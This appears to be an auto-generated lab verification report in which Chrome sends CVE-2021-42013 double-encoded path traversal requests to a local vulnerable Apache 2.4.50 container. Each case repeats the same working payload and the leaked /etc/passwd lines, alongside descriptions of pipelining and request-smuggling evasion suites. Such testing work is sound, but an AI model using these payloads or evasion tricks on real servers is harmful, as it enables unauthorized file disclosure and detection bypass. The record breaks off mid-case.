# Real Browser Verification — Input/Output Analysis

Generated 2026-08-18T17:00:09. Each case below ran in a **real headful Google Chrome** (Chromium 152) against the vulnerable Apache 2.4.50 container (CVE-2021-42013) on `localhost:8080`.

## How to read the evidence

For every case, `browser_check.mjs` captured the actual request Chrome dispatched (`<case>.req`: request line + headers) and the response Apache returned (`<case>.log`: status line + response headers + body). The two facts that confirm the leak are:

- **Input sent**: the request line, e.g. `GET /icons/.%%32%65/.%%32%65/.../etc/passwd HTTP/1.1`. Chrome transmits the `%%32%65` bytes literally — one URL-decode pass yields `%2e`, a second yields `.`, so Apache's double-decode (the CVE-2021-42013 flaw) collapses the encoded segments into `../../..`.
- **Output received**: `HTTP/1.1 200` with a body whose first line is `root:x:0:0:root:...` — i.e. `/etc/passwd` was read and rendered in the browser page.

> Note on transport-only techniques: the raw-socket suites delivered the malicious target via tricks a compliant browser cannot emit (HTTP pipelining, chunked framing, CL.TE smuggling bytes, slow/partial delivery, hand-written request lines, HTTP/1.0 tokens). The browser re-verifies the **server-side** half of each technique: the exact malicious traversal target those transports carried is dispatched by Chrome and confirmed to be decoded and served. Where the technique *is* the request target (Method suite `c5`/`a5`, Chained `*_query_target`), the browser reproduces it verbatim.

## 1. Basic HTTP Pipelining Evasion - strict (15 true-positive cases)

**Technique:** HTTP/1.1 request pipelining

*Technique confirmation:* The raw-socket suite embeds the malicious traversal GET among benign requests on a single keep-alive connection (clean-then-mal, buried behind N clean requests, body-framed POST, large benign body, malicious in the middle). A compliant browser never pipelines: Chrome opens its own connection and dispatches a single well-formed GET of the same malicious traversal target. The browser evidence therefore confirms the server-side half of the technique — Apache decodes the double-encoded target and serves /etc/passwd — which is the payload the pipelining layout delivered.

### `basic_c1_clean_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c1_icons_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c1_post_clean_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c2_three_clean_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c2_five_clean_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c3_mal_cl_body`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c3_mal_chunked_body`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c3_mal_body_first`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c3_mal_body_last`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c4_large_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c4_large_then_mal_post`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c4_two_large_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c5_clean_mal_clean`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c5_post_mal_post`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_c5_mal_mid_large`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

---

## 2. Basic HTTP Pipelining Evasion - all-leak (15 true-positive cases)

**Technique:** HTTP/1.1 request pipelining

*Technique confirmation:* The raw-socket suite embeds the malicious traversal GET among benign requests on a single keep-alive connection (clean-then-mal, buried behind N clean requests, body-framed POST, large benign body, malicious in the middle). A compliant browser never pipelines: Chrome opens its own connection and dispatches a single well-formed GET of the same malicious traversal target. The browser evidence therefore confirms the server-side half of the technique — Apache decodes the double-encoded target and serves /etc/passwd — which is the payload the pipelining layout delivered.

### `basic_a1_clean_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a1_icons_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a1_post_clean_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a2_three_clean_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a2_five_clean_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a3_mal_cl_body`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a3_mal_chunked_body`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a3_mal_body_first`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a3_mal_body_last`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a4_large_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a4_large_then_mal_post`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
